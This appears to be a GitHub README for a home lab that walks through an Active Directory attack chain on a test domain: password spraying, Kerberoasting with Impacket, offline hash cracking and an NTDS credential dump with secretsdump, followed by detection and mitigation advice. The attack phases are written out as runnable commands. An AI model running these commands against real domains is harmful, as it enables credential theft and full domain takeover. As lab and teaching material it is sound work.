# 🔥 Active Directory Attack Lab – Kerberoasting to Domain Compromise

---

## 📌 Overview

This project demonstrates a full Active Directory attack chain from initial access to complete domain compromise using Kerberoasting.

The lab simulates a real-world red team scenario where weak credentials and misconfigured service accounts are exploited to escalate privileges.

---

## 🔄 Attack Flow

Low Privileged User
⬇
Password Spraying
⬇
User Enumeration
⬇
SPN Discovery
⬇
Kerberoasting (TGS Extraction)
⬇
Offline Password Cracking
⬇
Service Account Compromise
⬇
Privilege Escalation
⬇
Domain Compromise (NTDS Dump)

---

## 🛠️ Lab Setup

### 🖥️ Environment

* Domain Controller: Windows Server 2022
* Domain: corp.local
* Attacker Machine: Kali Linux
* Tools: Impacket, CrackMapExec, John the Ripper

---

### 🌐 Network Configuration

* DC IP: 192.168.10.10
* Kali IP: 192.168.10.30
* Network: Host-Only + NAT

---

### 👤 Domain Users

* john → Low privilege user
* svc_account → Service account (SPN enabled)

---

📸 Setup Screenshots:
`Screenshots/Phase-0-Lab-Setup/`

---

## ⚔️ Attack Phases

---

### 🔹 Phase 1: Initial Access (Password Spraying)

```bash
crackmapexec smb 192.168.10.10 -u users.txt -p Password123 --continue-on-success
```

✅ Valid Credentials:

```
corp.local\john : Password123
```

📸 `Screenshots/Phase-1-Initial-Access/`

---

### 🔹 Phase 2: Enumeration

```bash
impacket-GetADUsers corp.local/john:Password123 -dc-ip 192.168.10.10 -all
```

🔍 Identified service account:

* svc_account

📸 `Screenshots/Phase-2-Enumeration/`

---

### 🔹 Phase 3: Kerberoasting

```bash
impacket-GetUserSPNs corp.local/john:Password123 -dc-ip 192.168.10.10 -request
```

💥 Extracted Kerberos TGS hash:

```
$krb5tgs$23$svc_account$...
```

📸 `Screenshots/Phase-3-Kerberoasting/`

---

### 🔹 Phase 4: Password Cracking

```bash
john --format=krb5tgs hash.txt
```

✅ Cracked Credentials:

```
svc_account : Service@123
```

📸 `Screenshots/Phase-4-Cracking/`

---

### 🔹 Phase 5: Post-Exploitation

```bash
crackmapexec smb 192.168.10.10 -u svc_account -p 'Service@123'
```

✔ Valid access confirmed
✔ SMB shares enumerated

📸 `Screenshots/Phase-5-Post-Exploitation/`

---

### 🔹 Phase 6: Privilege Escalation & Domain Compromise

```bash
impacket-secretsdump corp.local/svc_account:'Service@123'@192.168.10.10
```

💀 Extracted:

* Administrator hash
* Domain user hashes
* NTDS.dit data

📸 `Screenshots/Phase-6-Privilege-Escalation/`

---

## 🎯 Attacker Perspective

From a low-privileged domain user, I was able to:

* Identify a service account with an SPN
* Extract its Kerberos ticket
* Crack the password offline
* Gain authenticated access
* Escalate privileges to Domain Admin
* Dump all domain credentials

---

## 💥 Impact

* Full Active Directory compromise
* Credential exposure across domain
* Potential for lateral movement & persistence
* Complete control over domain resources

---

## 🛡️ Detection & Mitigation

### 🚨 Detection

* Monitor Event ID **4769** (Kerberos TGS requests)
* Detect abnormal spikes in ticket requests
* Identify unusual service account usage
* Monitor failed/suspicious authentication attempts

---

### 🛑 Mitigation

* Use **Group Managed Service Accounts (gMSA)**
* Enforce strong passwords (20+ characters)
* Rotate service account credentials regularly
* Remove unnecessary SPNs
* Apply least privilege principles
* Disable RC4 encryption (enforce AES)

---

## 💼 Why This Project Matters

This project demonstrates practical, hands-on experience with real-world Active Directory attack techniques used in red team engagements, along with defensive considerations.

---

## 🚀 Future Enhancements

* Pass-the-Hash attacks
* BloodHound attack path analysis
* Lateral movement techniques
* Persistence mechanisms

---

## 🧑‍💻 Author

cybe07
